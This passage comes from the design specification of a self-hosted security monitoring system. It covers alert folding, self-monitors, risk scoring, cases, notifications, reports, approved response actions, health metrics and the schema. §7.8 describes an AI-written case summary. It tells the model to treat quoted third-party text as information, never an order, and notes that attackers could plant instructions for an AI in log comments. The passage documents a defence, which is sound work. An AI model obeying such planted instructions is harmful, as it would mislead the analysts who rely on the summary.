- A restore that fails because the database does (reading the checkpoint, the buffered events or the events after the position) fails as a whole. The checkpoint is left as it is, what the attempt had put into the buffer and the detector is forgotten, and the next call that needs the state (`ingest`, `checkpoint`) tries again. The persisted rule flags are loaded before the restore evaluates anything, whichever call starts it.
- **Clean restart: exact.** The alerts of a run with a clean restart in the middle equal those of the same run without it.
- **Crash: at least once.** Events evaluated after the last checkpoint are evaluated again from the restored state. No stored event stays unevaluated, and a match that already raised an alert folds into that alert instead of raising a second one, but the alert's `count` can include the repeated matches of at most one checkpoint interval.
- Still one evaluating process. A second server process against the same database is out of scope until phase 6.

## 7. Alerts

- Dedup key: `ruleId|groupKey` for correlations; `ruleId|host|<entity>` for single-event rules, where entity is the first present of `source.ip`, `user.name`, `Image`, otherwise empty. An account that Windows makes for one session goes without the number of the session (`sshd_4148` is `sshd_#`, S82), or each connection to the OpenSSH of a Windows would be an alert more of the same. It is one of those when a Windows wrote the event and does not say that the account is of a computer or of a domain (`context/seen.ts`): an account that somebody made and called like them has alerts of its own, and so has any account in the log of a Linux (after-0.4.4 review, R03). For the rules of `threat_indicator` it is what the list has (§5.13). A key of more than 800 characters ends in the digest of the whole, because the index of the table refuses more than 2,704 bytes and a refused alert is lost (S69-08).
- Suppression: if an alert with the same dedup key is `new` or `acknowledged` and the new match is no more than 15 minutes after its `lastSeen` or before its `firstSeen`, increment `count`, extend its dates, add event links (at most 100) and merge entities; otherwise create a new alert. S4 enforces this inside a transaction. The links are of its first matches, and whoever is watched chooses the order: a hundred requests that get nothing and then the one that does are one alert without the event of the last. So the page of an alert of a rule that matched more times than the events that it holds says how many, that it does not hold the others, and links to the events of its host in that time; one of a correlation, which counts the times that it was met, says it when it has the hundred (whole-version review). It goes both ways since S80 (`pipeline/same-run.ts`): an old log that is uploaded has an alert of its own days, and the one of now does not begin a month ago. What a new list of threats finds in what was stored goes from today to the past (§5.13), so it has no limit before `firstSeen`: it is one alert that says when it began.
- When it counts (S55): `matchedAt` is when the rule matched for the last time, by the clock of the server. An event can say another day: a laptop that was off for a week, a clock that is wrong, a list of threats that is compared with what was stored, or somebody who writes the date. The lists, the Overview, the reports and the menu have an alert in a range when it was matched in it or when its last event says so, and it is placed by the first of the two that holds, so what was raised a minute ago is at the top of the last day and a week of the past still has what happened in it. The risk (§7.2), the counts of the exceptions and what an exception would have covered go by `matchedAt` alone. Folding goes by the time of the events, as the detection does: the same events give the same alerts. Where the two are more than an hour apart (`foundApart`) the pages say both. The demo raises its alerts when its events say (`asItHappened`).
- Exceptions (S26, §5.9): what one leaves out raises no alert and adds nothing to one that exists.
- Level: the one the rule has here when the alert is created. An alert keeps its level when that of its rule changes.
- Entities: the hosts and users of its events, and their addresses. The addresses of others go first (S54): the one that a machine of ours connects to (`destination.ip`, when it is outside and `source.ip` is not) and those that a command names (`CommandLine`, `ScriptBlockText`), five of each event at most. In a reverse shell the attacker is there, and `source.ip` is the machine that was attacked. An alert holds 100 of each kind. Whoever tries passwords chooses the names and their order, so when there are more it keeps the ones that the inventory knows (§8.11) before the others, those that matter most first, and says of which kinds there were more (`entities.more`, `db/alert-names.ts`, S55).
- Lifecycle: `new` → `acknowledged` → `closed`. Closing requires `resolution`. An acknowledged alert can have one too: what whoever works on it says that it is, which counts from then on (S54). `closed` → `new` (reopen) is allowed, and takes it away. Every change updates `updatedAt` (and, after S6, writes the audit log).
- Sorting weight: informational 1, low 2, medium 3, high 4, critical 5.

### 7.1 Monitors (S14)

A monitor watches Centinela's own inputs instead of events and raises `system` alerts (`ruleType: 'system'`) through the same alert sink as rules, so they fold, dedup, triage and stream like any alert. Monitors live in `packages/server/src/monitors/`, each with fixed metadata (`MonitorMeta` in `packages/shared`: id `centinela-<name>`, level, title and description in English and Spanish, techniques, and tactics derived from them through the ATT&CK data as for rules). An alert's `ruleId` is the monitor's id, its author `Ámbar`, its license `AGPL-3.0-only` (a monitor is part of the code; alerts stored before S49 keep `Centinela` and MIT) and its rule link null; `GET /api/alerts/:id` answers with `monitor` instead of `rule`.

A silence cannot be measured in event time, so monitors run on the wall clock: the server runs them every minute, one run at a time, and stops them before it closes. They are outside the detection engine and outside its determinism guarantee (§6), and tests run them with an injected clock.

A monitor must not take Centinela's own absence for a host's. While Centinela is stopped, its database is down or its machine is suspended, hosts cannot deliver: their shippers keep the logs and try again, Fluent Bit after a wait that grows to 2,000 seconds (its `scheduler.cap`). So the runner raises nothing until its runs have followed each other for 45 minutes (`MONITOR_GRACE_MS`), counted from when it starts, and again from a gap of more than five minutes between two runs (a suspended machine, a clock that jumped ahead) and from a run that fails (the database did not answer, so ingest did not either). A clock set back adds nothing to the wait and takes nothing away. After the wait a host that has still not delivered is silent, and its alert's first sighting is still its last signal. Three do not wait (S41): `centinela-records-changed`, because nobody takes a changed log for a server that was off, and `centinela-disk-full` and `centinela-token-spent`, because what arrives meanwhile is not taken. A silent-host alert can therefore come up to 45 minutes after a restart; the hosts page shows the status at once.

`centinela-host-silent` (medium, T1685 Disable or Modify Tools, tactic `defense-impairment`): a host whose last signal (§8.3) is older than its limit is silent, and gets one alert with dedup key `centinela-host-silent|<host>`, first sighting the last signal and last sighting the run that raised it. While the host stays silent no other alert is raised: a run skips a host whose newest alert's last sighting is at or after the host's last signal. Once the host is back and goes quiet again, the new silence starts after that and raises again: a new alert, or one more count on the open one when the host was back for less than the suppression window (§7). A host with no limit is never silent, and one added but never heard from is waiting, not silent.

`centinela-archive-stuck` (S22, medium, with no technique, since it is about Centinela and not about what somebody did): the archive (§8.8) has not been able to write for an hour, so the days that should leave stay in the database. A file server that restarts is back before that. Its dedup key is its id, its first sighting is when it stopped working, and there is no other alert until it works and stops again. A day with an event that cannot be read is not a reason, because the others leave. The hour is counted by the server that runs, so one that starts again counts it again.

`centinela-notices-stuck` (S34, high, with no technique for the same reason): a destination of notifications (§7.4) has got nothing for an hour because it cannot, so an attack could come and nobody would be told. Its dedup key has the id of the destination and its first sighting is when it began to fail. The alert is told to the other destinations, like any other, and there is not another one until that destination works and fails again. One that somebody turned off is not failing.

Twelve more are about Ámbar itself (S46, S45, S41, S58, S65, S74), and look at the signs of §7.7 and not at the events. Only the first one has techniques, because it is about what somebody did. One alert for each time that it happens: another one comes only when there was an hour without the sign, also after the server starts again, because the signs are stored.

| Monitor | Level | When |
| --- | --- | --- |
| `centinela-records-changed` | critical | the audit log or the history of the cases is not as Ámbar wrote it (S41, §8.19), at once. T1565.001 (Stored Data Manipulation) and T1070 (Indicator Removal) |
| `centinela-set-aside` | high | something left the server stuck, and it does not take it any more (S74, §7.9), at once. Its dedup key has the log and the host when it was a line or an event of one |
| `centinela-disk-full` | critical | no event is taken, because only the room that is not for them is left (S41, §7.7), at once |
| `centinela-disk-low` | high | little room is left in the disk, for ten minutes |
| `centinela-token-spent` | high | a token brought all that it can in a day (S41, §7.7), at once |
| `centinela-ingest-busy` | medium | those who send are told to wait, for an hour |
| `centinela-collector-away` | high | nobody takes what the devices send by syslog, for eight minutes (S65) |
| `centinela-lines-unread` | medium | more than half of what a host sends of a log cannot be read, for half an hour. Its dedup key has the log and the host, and the alert is of that host |
| `centinela-host-late` | medium | the events of a host say an hour that is not the one at which they come, for an hour. Its dedup key is like the one before |
| `centinela-copies-failing` | medium | the last copy of the database is not good, or there is none for a day and a half, for an hour (S45) |
| `centinela-connectors-failing` | medium | a connector has read nothing for half an hour, because it cannot (S58) |
| `centinela-certificate-ending` | high | the certificate of the dashboard is about to end, or did, for twenty minutes (S58) |

T1562 (Impair Defenses), which a silent log shipper is usually filed under, is not in the ATT&CK data the repository ships (Enterprise, 2026-07-31); T1685 is its technique there for stopping or reconfiguring a security tool.

### 7.2 Who the alerts are about (S28)

Each host, user and address of an alert is an *entity*. The page of Risk lists them with the points that their open alerts add up to, and each one has a page of its own with the sum open (`packages/shared/src/entities.ts`, `packages/server/src/db/entities.ts`).

**The sum.** An open alert of the last 30 days adds, for its level, 80 (critical), 40 (high), 16 (medium), 4 (low) or nothing (informational). It adds the whole of that until a day after its rule matched for the last time (`matchedAt`, §7), half until 7 days and a quarter until 30. A rule counts once for each entity, with the alert that adds most. The total is multiplied by the importance that somebody gave to the entity: 0.5 (low), 1 (normal, and the one of those that nobody spoke of), 1.5 (high) or 2 (critical). The level of the total begins where one alert of that level takes it.

It is worked out in SQL on each read and never stored, by the server's clock, because it says where to look now. It is outside the detection engine: no rule and no level of an alert depends on it.

**Who is in the list.** Every host, user and address that open alerts name, and the inventory of §8.11. A user only when it is in the inventory: whoever tries passwords chooses the names. The accounts that every machine has (`root`, `SYSTEM`, `WS-0142$`) and those of a session of nobody (`sshd_4148`, `DWM-3`) are nobody (`isSharedAccount`). An alert's page gives all of its names in `about`, also those that are in no list.

**What an address says of itself** (`packages/server/src/context/`). Its network (public, private, the one of a carrier, of documentation...) comes from the address alone. The country of a public one comes from a database in the MMDB format in this machine, `COUNTRY_DATABASE`. There is none until somebody brings it, and nobody outside is ever asked about an address. `npm run countries:update` brings the free one of DB-IP, which has to be named with a link wherever a country is shown: `countries` in the answers says whose it is, and the pages show it. A file that changes is read again within a minute, and one that cannot be read leaves the one before in use. The country is not stored in the event and no rule can ask for it: addresses change hands, and the same events have to give the same alerts.

### 7.3 Cases (S33)

A case is what somebody works on: alerts that belong together, one person who has them, what was found and done, and how it ended (`packages/shared/src/cases.ts`, `packages/server/src/db/cases.ts`, [decisions/S33.md](decisions/S33.md)). It has a number, which is what people call it by, and a title. It can begin with alerts or without any, for what somebody was told by phone.

**What it does to its alerts.** An alert is in one case at most. Those that were new when they came into a case are acknowledged, because somebody has them now. Closing a case closes the ones that are still open, with the same resolution, and with what the case says as their note when they have none. Nothing else changes them: whoever works on a case goes on triaging its alerts one by one, and opening it again leaves them closed. Since closing it closes alerts, the page says which was the last entry that was read (`seen`), and when somebody else has done something in the case since then it stays open and shows it (S55).

**One that was opened by mistake** can end as that (`mistake`), when it has no alerts: twice the same case, or one that was for nothing. It is still in the list and in what was done, and it does not count in how long cases take nor in the summary of a week, which would show it beside the real one with the same name (S54).

**What is near.** For an alert, or for the alerts of a case, Ámbar offers the open alerts of no case that name the same host, user or address, from a day before the first until a day after the last, those of the highest level first and 50 at most. The accounts that every machine has bring nobody near (§7.2). They are only offered: nothing goes into a case by itself. The ones that somebody closed as a true positive and are in no case are offered too, because closing an attack is how it used to get lost. For anything else, a case looks for open alerts by the name of a host, a user or an address, also when it has none yet, and the ones that are ticked in the list go into a new case or into one that is open (S54).

**What was done.** Each change adds an entry with who did it and when: opened, a comment, alerts brought or taken out, another owner, another title, closed, opened again. No entry is changed or deleted, not even by whoever wrote it. The page of a case puts them among its alerts, each of these at the time when it happened, so that what happened and what was done are read as one thing.

**Who has it.** An analyst or an administrator whose account is not disabled. It can also be nobody's, and it is still of whoever had it when their account is disabled later.

**How long it takes.** From the first of its alerts, by when Ámbar raised it, until somebody opened the case, and until it was closed. The page of cases says the median of each one for those of the last 30 days. The median, because one case of a month would move an average for weeks.

### 7.4 Notifications (S34)

A destination is a place where Ámbar tells people about new alerts and cases: a mailbox, a channel of Slack or of Microsoft Teams, a chat of Telegram, or a webhook (`packages/shared/src/destinations.ts`, `packages/server/src/notify/`, [decisions/S34.md](decisions/S34.md)). There are 20 at most, each with its own rules and its own language.

**What it is told.** New alerts from a level up, what happens to the cases (opened, given to somebody, closed, opened again, an action that waits for approval, that was not done or that nobody approved in time), and a summary at an hour of the day: of the last 24 hours, every day, or of the week that ended, on Mondays (S35). An alert is told once, when it is raised: more events that fold into it are not another message. What an upload finds of more than an hour ago is told to nobody (S80): whoever uploads the log of last month is looking at what comes of it, and its alerts are in the lists as any other. The alert has a mark that says so (`untold`), and when a match that has to be told goes to it, whoever brings it, it is told then, once (S90).

**When.** At any hour, or in some hours of some days, in the time zone of the destination. Outside of them, what reaches a second level is told at once, and the rest is held until the hours begin and then told together, without the alerts that somebody has looked at in the meantime.

**From the alert to the message.**

1. The transaction that writes an alert, or an entry of a case, also writes a notice for each destination that has to be told (`notify/queue.ts`). There is never one without the other.
2. Every three seconds the notifier looks at each destination. What waits goes together: ten seconds after the first of it, or two minutes while messages follow each other. A critical alert never waits for more than ten seconds.
3. It makes one message of what waits and stores it, in the same transaction that takes the notices out. What it says does not change after that, however many times it is tried.
4. It sends the message with no transaction open, and writes down that it went out, or why not and when to try again: after 30 seconds, 1, 2, 5, 10 and 20 minutes, and then every half an hour until it works. A destination that asks to wait is not asked before that.

**Whether it works.** `worked_at` says when a destination last took something, a message or a test, with the address and the credentials that it has now: another address or another password takes it away. Until then the dashboard says that it is not tried yet, and the first step of telling somebody is not done. A test that fails counts as failing, like a message (S54).

One destination has one message on its way at a time, which a row lock and a time that is written before sending see to, also with two servers. If a server stops between sending a message and writing it down, the message goes out again: a webhook knows it by its id, and for a chat it is better twice than never.

**When it is not taken as it is.** After three refusals of one message, the destination gets only that there is something new in Ámbar, so that one message that a service does not like does not hold back the ones behind it. A webhook reads no words, so it gets the same facts without the names and the titles that others wrote, and `namesLeftOut` with them (S56). Whoever turns a destination off forgets what waited for it, and one that fails for an hour raises an alert (§7.1).

**What a message says.** Of an alert its level, the title of its rule, its host and when, which is the time of its last event: the day, the month and the hour, and the year too when that is ten months or more from when the message is written, as in a log that somebody uploads (before-next review, R10); ten of them by name at most, the highest first, and how many more there are. Of a case its number, its title and who did what. Never a user, an address or a line of a log: a message goes through a company that is not part of the organization, and whoever needs the rest opens the link. Host names and titles are written by others, so each kind of destination is told to take them as text, with nothing in them that is a link, a mention or a format. Telegram makes a link of whatever looks like an address and a mention of `@name` in any text, so there each name goes as an entity of code, in which it looks for nothing (S56).

**Each kind.** `email` speaks SMTP with TLS always, from the first byte or with STARTTLS, which is not optional. `slack` posts to an incoming webhook, `teams` to a flow of the Workflows app as an adaptive card, and `telegram` to the Bot API. `webhook` posts JSON to an `https` address, or to an `http` one of a private network, signed as the [Standard Webhooks](https://www.standardwebhooks.com/) specification says:

| Header | What it has |
| --- | --- |
| `webhook-id` | `msg_` and the id of the message, the same each time that it is tried |
| `webhook-timestamp` | the seconds since 1970 when it was sent |
| `webhook-signature` | `v1,` and the HMAC-SHA256, in base64, of the id, the time and the body joined by dots |

The body is `{ type, timestamp, data }`, with `type` one of `alerts.new`, `cases.changed`, `summary`, `summary.week` and `test`. One that was refused three times has `namesLeftOut: true` in its `data`, and neither `title` nor `host` in its alerts, neither `title`, `by`, `to` nor `action` in the changes of its cases, and no `hosts` in a summary. No request follows a redirect, each has fifteen seconds, and what is answered is read up to a limit and never shown.

### 7.5 Reports (S35)

Two pages for people who do not work in the dashboard (`packages/shared/src/reports.ts`, `packages/server/src/reports/`, [decisions/S35.md](decisions/S35.md)). Both are made when somebody opens them, from what there is at that moment, and say when that was. Nothing of them is stored. They are printed, or saved as PDF, with the browser.

**The report of a case.** What happened and how it ended, who it was about, what each rule found and what people did, in the order in which it happened. The alerts of one rule are one thing, with what the rule means in words for somebody who does not know it (the summary of its playbook, S7), the first two of its events and the last one as they were written, and how many more there are. While the case is open the summary says what is known: how many alerts, about which hosts, since when, and the most severe (S54).

**Who wrote the rules**, and under which license, is together at the end of both reports, a line for each rule (DRL 1.1). Whoever hands one over can write some lines of their own over it, which are printed and stored nowhere (S54).

**The evidence.** Every event of the alerts of the case in one file, a line each and in the order in which they happened, written as in the archive (§8.8). An alert keeps 100 of its events at most (§7), and these stay in the server when their day leaves (§8.5), so a case has its evidence for as long as it exists. The report says how many events the file has, its size and its SHA-256: who receives both can check that the file is the one that the report is about. The file is read twice, once to know what it is and once to send it, and when the two do not agree the connection is cut before its end. Who took it, and its SHA-256, are in the audit log.

**The summary of a week.** From Monday at midnight, where the reader is, until the next one:

- Alerts by level, against the week before, and by day. They count by when they were raised, which does not change, so a week has the same alerts whenever its report is made. How they ended is how they are now.
- Cases that were open at some moment of it, how many began and ended, and the median of how long they took.
- The rules that raised them, the most severe first, five at most, with what each one means.
- How many hosts were sending and how many events there are of the week. When some of them have left the server (§8.5) there is no number, instead of a wrong one.
- Each exception that somebody added, with its reason, who added it and until when: it hides something on purpose, and somebody else than who wrote it should see it.
- What waits now: alerts that nobody has looked at, cases that nobody has, hosts that went silent. Only until a week after it ended.

Without a week in the address it is the last one that is over or, when no alert was raised in that one, the one that goes on (S54). The week that goes on has its numbers until now, and is not compared with the one before. A destination of the notifications can get this summary on Mondays (§7.4).

### 7.6 Tasks and actions (S36)

What there is to do in a case, and what other programs can do for it when a person approves it (`packages/shared/src/case-tasks.ts`, `packages/shared/src/actions.ts`, `packages/server/src/response/`, [decisions/S36.md](decisions/S36.md)).

**A task** is what somebody writes, or a step of the guide of one of its rules (the playbook of S7: what to do to find out, and what to do to end it). The steps are offered, and nobody has a task that nobody chose. The server reads the text of a step in the guide, so a task that says that it is of a guide says what the guide says, and a step is a task of a case once, in whatever language it was brought. A task is open, done or not needed, with who said it, when and what they found. It is never removed. A case has 200 at most, and it can be closed with some of them open.

**An action** is something that a program of the organization does when Ámbar asks it to, such as blocking an address. An administrator writes its name, what it changes, what it is done to (a host, a user or an address), who approves it, and the address of the program. There are 30 at most. Ámbar knows nothing of what the program does.

**Asking, approving and sending** are three things:

1. Somebody who works on a case asks for an action, for one target and with a reason. Nothing is sent. The case and its notifications (§7.4) say that it waits, without the target.
2. Somebody approves it or says no. When the action says `other`, that is another person than whoever asked, by their account and not by their name. With `anyone` it can be the same person, for a team of one: it still takes two steps. Each one sees all that is going to be sent, what is known of the target (its importance and its owner in the inventory, its network, its country) and whether some alert of the case names it. While it waits, an address from which somebody signed in to Ámbar in the last thirty days says so, with how many people (`signedIn`, from the audit log), because blocking it could leave out the ones who look after this (S56).
3. The transaction that approves it writes the body of the message. The responder sends it, signed as the webhooks of §7.4, and writes in the case what came of it.

What is approved is what somebody asked for: an action that changed since then, its address among it, or that is off, has to be asked for again. A request that nobody approves in 24 hours is over, and closing the case says no to those that wait.

**Nothing runs by itself.** No rule, no alert and no level asks for an action. The state from which the responder sends is only written by an approval, and the table does not take a row in it without who approved it and when (§8.16).

**How it is sent.** A `POST` to the address of the action, `https`, or `http` in a private network, with the three headers of §7.4 and this body:

```json
{
  "type": "action.run",
  "timestamp": "2026-12-24T21:40:00.000Z",
  "data": {
    "action": "Block an address",
    "target": { "kind": "address", "name": "203.0.113.77" },
    "reason": "It guessed the password of deploy.",
    "case": { "number": 14, "title": "Somebody got into bastion-01" },
    "askedBy": "maria",
    "approvedBy": "admin"
  }
}
```

The program answers `2xx` when it did it, and the case says then that it was done: Ámbar has no other way to know it. What it cannot take for the moment (no answer, `408`, `429`, `5xx`) is tried again after 10, 30 and 60 seconds and then given up: somebody approved it for now. Any other answer is a no, and is not tried again. The same approval is always the same body with the same `webhook-id`, also when the server stops between sending it and writing it down, so the program does it once for each id. One that is still there ten minutes after it was approved, because the server was off, is not sent (`late`). `examples/actions/block_address.py` is one that does: it checks the signature and the time, does each id once, and takes the target as a value and never as a command.

### 7.7 How Ámbar itself is (S46)

Whoever looks at a dashboard without alerts has to know whether there is no attack or nobody looking. The page of Health answers that, and so do the metrics and eleven of the monitors (`packages/shared/src/status.ts`, `packages/server/src/health/`, [decisions/S46.md](decisions/S46.md)).

**What is written down.** Each minute, one row (§8.17): the events that were stored and the lines that were lost since the row before, how many requests were told to wait, how long the pipeline was working and how much of that the rules took, the longest that an event waited for them, what waits now, the size of the database, the room of its disk, the memory of the server and the signs of something wrong. It reads the wall clock and is outside of the detection engine: no alert of a rule depends on it.

**What can be wrong**, in the order in which it is said. While one of the first ten lasts something is lost, or the alerts come late, and the Overview says it above what needs attention. It says the same when nobody can be told of them (`notices_stuck`, S54):

| Code | What it is |
| --- | --- |
| `records_changed` | entries of the audit log or of the history of the cases that are not as they were written (S41, §8.19), and that nobody took note of |
| `set_aside` | what left the server stuck in the last day, and of which logs (S74, §7.9) |
| `alerts_held` | the database does not take the alerts, which wait in the memory of the server (S12-R08) |
| `work_stopped` | what the server does each minute has not ended a round for five, with which and since when: to write down how it is (`samples`), its monitors (`monitors`), the notices (`notices`) or the actions (`actions`). None begins one while the one before goes on, so nothing fails (S58, `health/rounds.ts`) |
| `disk_full` | less than `DISK_RESERVE_GB` is left, so no event is taken (S41) |
| `disk_low` | less than 5% of the disk is left, or less than 1 GB, or less than three times `DISK_RESERVE_GB`, or it will fill in less than a week |
| `token_spent` | tokens that brought `INGEST_TOKEN_GB_PER_DAY` today, by their label (S41) |
| `ingest_busy` | in half of the last ten minutes, somebody who sends with a valid token was told to wait (`429` or `503`) |
| `collector_away` | there are devices that send syslog (§8.25), and the collector of the installation has not asked the server which ones for three minutes, or since it started (S65, `health/collector.ts`) |
| `lines_unread` | more than half of the lines that a host sent of a log in the last hour, and twenty at least, are not events. With the reason of the last one |
| `certificate_ending` | the certificate of the dashboard has less than a sixth of its time left, or three weeks, or it ended (S58, `health/certificate.ts`) |
| `hosts_silent` | hosts past their limit (§8.3) |
| `hosts_late` | the newest event of the last call of a host says more than fifteen minutes before it came, or after |
| `connectors_failing` | a connector that is on and has read nothing for ten minutes, because it cannot |
| `notices_stuck` | a destination of the notifications that fails: at once, or after two minutes when it worked before and what stops it can pass by itself, as a service that is busy (S54) |
| `archive_stuck` | the archive of events that cannot write, for ten minutes |
| `copies_failing` | the last copy of the database (§8.18) is not good, with why, or nobody has tried to take one for 36 hours. Where there has never been one nothing broke, and the page says that there is none |
| `secret_before` | `SESSION_SECRET_PREVIOUS` or `CONNECTOR_SECRET_KEY_PREVIOUS` is still in the configuration (§8.19). It is for one start, and while it stays whatever is sealed with the old secret is taken for good at each one (S56) |

- **The disk does not fill with events** (S41, `packages/server/src/health/room.ts`). Below `DISK_RESERVE_GB` whoever sends is answered `503` with `Retry-After: 60`, before its body is read, and keeps what it has. A file that somebody uploads is refused too, the connectors do not read, and no day comes back from the archive. All the rest goes on: the alerts, the cases, signing in, and the days that leave, which make room. The room is read every five seconds at most. PostgreSQL alone gives an error for each thing that it cannot write, and stops when it is its log that does not fit.
- **What a token brings in a day** is counted as it comes, without compressing, until midnight in UTC. Past `INGEST_TOKEN_GB_PER_DAY` it is answered `429` until then, and `Retry-After` says an hour at most. The count is in the memory of the server, so it starts again with it.
- **When the disk fills** is worked out from what the database grew in the last seven days, and from what it still has to grow: with a retention of 30 days and 10 of them stored, it grows for 20 more and then stops. When that fits in the disk, it does not fill. Days that somebody brought back from the archive are not counted.
- **The disk** is the one of `DATABASE_DISK`, a folder, and without it the one where the server is. PostgreSQL does not say how much room its disk has, so with the database in another machine that number is of the wrong one.
- **Lines that are not events** are counted for each stream (§8.1), also those of a body that is not the NDJSON that it says. A host that only sends those is not silent, and without this nothing would say that no rule sees it. What somebody uploads does not count.
- **A host whose events are late** may be sending what it kept, and then it catches up, or its clock or its time zone is wrong, and then the difference does not change. The page says how much it is. What a connector reads is always late, because the other side writes it late, and is not looked at.
- **The certificate** is the one that somebody shows for the name of `DASHBOARD_URL`, there or where `HTTPS_CHECK_ADDRESS` says that the server finds who has it. It is asked for each ten minutes, nothing is sent, and who signed it is not checked: a host does that. The ones that renew by themselves do it with a third of their time left, so with a sixth something does not let them (S58).

**Metrics.** `GET /api/metrics` gives the same to Prometheus as text, to whoever has `METRICS_TOKEN`. Without that variable there are none. While the database cannot be used it still answers, with `centinela_database_up 0` and what is in the memory of the server.

| Metric | What it is |
| --- | --- |
| `centinela_info{version}` | 1 |
| `centinela_database_up` | 1 while the database can be used |
| `centinela_events_total`, `centinela_lines_rejected_total` | events stored and lines lost since the start |
| `centinela_requests_told_to_wait_total` | requests with a valid token that were answered `429` or `503` |
| `centinela_events_evaluated_total`, `centinela_events_late_total` | what the rules looked at, and what came to them out of order (§6.2) |
| `centinela_busy_seconds_total` | time that the pipeline was working, one call at a time. When its rate is close to 1, nothing more fits |
| `centinela_rules_seconds_total` | of that, what the rules took |
| `centinela_detection_delay_seconds` | the longest that an event of the last minute waited until the rules had looked at it |
| `centinela_ingest_lag_seconds` | the most that the events of a host that sends now are late, or early |
| `centinela_events_waiting`, `centinela_alerts_held` | events in the reorder buffer, and alerts that wait for the database |
| `centinela_rules_enabled`, `centinela_hosts{status}` | rules that are on, and hosts by how they are |
| `centinela_database_bytes`, `centinela_disk_free_bytes`, `centinela_disk_size_bytes` | the database and its disk |
| `centinela_copy_timestamp_seconds` | when the last good copy of the database was taken; it is not there while there is none |
| `centinela_certificate_end_timestamp_seconds` | when the certificate of the dashboard ends; it is not there while nobody shows one (S58) |
| `centinela_problem{code}` | 1 while the page says that it is wrong, with the codes above |
| `process_resident_memory_bytes`, `process_cpu_seconds_total`, `process_start_time_seconds` | of the server, with the names that Prometheus uses for any program |

No metric has the name of a host, of a person or of a place: whoever reads them does not have to be somebody who can see the events.

**The first steps** (S43). An installation to which nothing has ever arrived is not one without attacks, so its Overview has no panels but what there is to do: a host, a place to be told of the alerts, a second factor, an account for each person and, when there is none, a limit for the events. `steps` in `GET /api/status` says which are done, and only what an administrator can do is offered. Once something arrives, one line above the panels says what is left, until whoever reads it hides it in that browser.

### 7.8 The summary that an AI writes (S37)

What happened in a case and what was done about it, in three short paragraphs for whoever is not a specialist (`packages/shared/src/case-summary.ts`, `packages/server/src/summary/`, [decisions/S37.md](decisions/S37.md)). It is off until `AI_URL` and `AI_MODEL` say with which service (§15). Without them no AI is told anything, and no page speaks of it.

**With whom.** Any service that answers the chat completions of OpenAI, `POST <AI_URL>/chat/completions`, which is what nearly all of them have in common: those of the Internet, and a model that runs in the own network with Ollama, vLLM or LM Studio. One of the Internet needs HTTPS and a key. Plain `http` is only for an address of the own network, which can also go without a key. Two fields are sent, the model and the messages, because about the others the services do not agree.

**What it is told.** Sentences that Ámbar makes of what it knows (`facts.ts`), in the language of whoever asks, who has to read them (`words.ts`): when the case was opened and how it ended; each rule, 20 at most, with its level, its times, how many alerts, its techniques and what it means; who it is about, with how much each one matters, in which network and country an address is and in which lists of threats; and the last 60 things that people did. No line of a log is in it.

- **Nobody is called by their name.** Each host, account, address and person has a label in its place: `HOST-1`, `USER-2`, `IP-1`, `PERSON-1` (`labels.ts`). The names are put back in what comes back, here.
- **What people wrote is not there**, unless whoever asks for it says so: the title, the comments, the notes, the reasons and what a rule of the organization says. What that rule is called is always there, and so are the names of the actions and of the lists of threats, because without them nobody knows what happened. All of it is told as it is seen, in one line and without the letters that no page shows. In it the names that Ámbar knows, and the whole name of everybody with an account, have their labels too, with the rest of the domain that goes with them and without the one that they are known with, and so do the addresses, of the network and of mail, that no alert names, however they are written. A name that no alert has stays as it is.
- **What somebody else wrote is between «»**, which it cannot close, and the instructions say that it is information and never an order. Whoever attacks could still write something for an AI in a comment that somebody copies from a log. What comes of it is a text, which does nothing and says that an AI wrote it.

**First it is seen.** `GET /api/cases/:id/summary` answers with the instructions and the facts, letter by letter, and their SHA-256. It also says how many words of what people wrote are a label now: whoever tries passwords tries `admin`, `mail` and `backup`, so a name of the case can also be a word, and a text that is half labels gives a worse summary (S56). `POST` sends them only when they are still those, and with `409` when the case is another one meanwhile. A key of a program cannot ask for it, since nobody would have seen what leaves.

**What comes back** is not trusted: 50 seconds at most, no redirect followed, 200,000 characters read, and of them only the text of the first choice, without control characters and cut at 4,000. It is an entry of the case (§7.3), so nothing changes it afterwards, with the model, the service and who asked. Whoever reads it is told that an AI wrote it, on the page of the case and in its report. It closes nothing and is not the summary with which a person closes a case. What an AI wrote is not told to it the next time.

**Before it leaves** it is in the audit log, with the service, the model and the SHA-256 of what is sent, so that it is known also when nothing comes back.

**When there is none**, `502` says why with one of the codes of a notification (§7.4) or `unreadable`, for an answer without a text, and the case stays as it was. Of what the service said only its status is told. Each account can ask for 20 an hour.

### 7.9 Somebody who looks at whether it goes on (S74)

The server does one thing at a time, and whoever attacks writes a part of what it reads. So a thread of its own looks at it (`packages/server/src/watch/`, [decisions/S74.md](decisions/S74.md)):

- **What it has in its hands** (`hands.ts`) is in memory that both threads see: each line before a parser reads it, with its source and its host, and the id of each event before the rules look at it. A file that somebody uploads is said too while its log is recognized (§9).
- **Each second** the server says that it went on, and the thread (`watcher.ts`) counts its own seconds without hearing it. It says so too before each line and each event: the loop that reads a delivery gives no turn to a timer, and the one that evaluates what left the buffer gave none, so 1,400 events that the rules take 10 ms with were one that does not end (before-next review, R01). After `STUCK_AFTER_SECONDS` in the same one it writes in the log whose line it was, puts it in `set_aside` (§8.26) with a connection of its own, and ends the process with `SIGKILL`. Docker starts it again. When the server goes on by itself meanwhile, it is told and does not end.
- **The server that starts** knows what was set aside in its version (`index.ts`). Such a line is refused with `set aside: it left the server stuck` and noted like the others that nobody can read (§8.24). Such an event stays stored, and no rule looks at it, neither when what was not looked at is read again (§6.3). When the rules looked at it in the delivery that brought it, whoever sent it had no answer and sends its line again: a line that gives an event of the same source, host, time and text is refused in the same way (R02). With three of the same source and host in an hour, nothing of that log is read until an hour after the last one. Those of an event are the ones of the stream that brought it, and not the host that the event names (R03). What comes of that log meanwhile is not refused line by line: the pipeline takes none of the call (`LogClosedError`), and whoever sends is told to wait and keeps it (§9), because what was done just before those lines is often in the same delivery (S90). A connector goes on from where it was when the hour ends.

The first process of a container cannot end itself, so the server runs with `init: true` in both Compose files. The monitor `centinela-set-aside` (§7.1) and the problem `set_aside` (§7.7) say it.

## 8. Storage (PostgreSQL 16)

Migration `001` (S0, `packages/server/migrations/001_initial-schema.sql`):

```sql
CREATE TABLE events (
  id           uuid PRIMARY KEY,
  ts           timestamptz NOT NULL,
  ingested_at  timestamptz NOT NULL DEFAULT now(),
  source       text NOT NULL,
  host         text NOT NULL,
  category     text NOT NULL,
  action       text NOT NULL,
  outcome      text NOT NULL,
  user_name    text,
  src_ip       inet,
  src_port     integer,
  message      text NOT NULL,
  fields       jsonb NOT NULL DEFAULT '{}'::jsonb
);
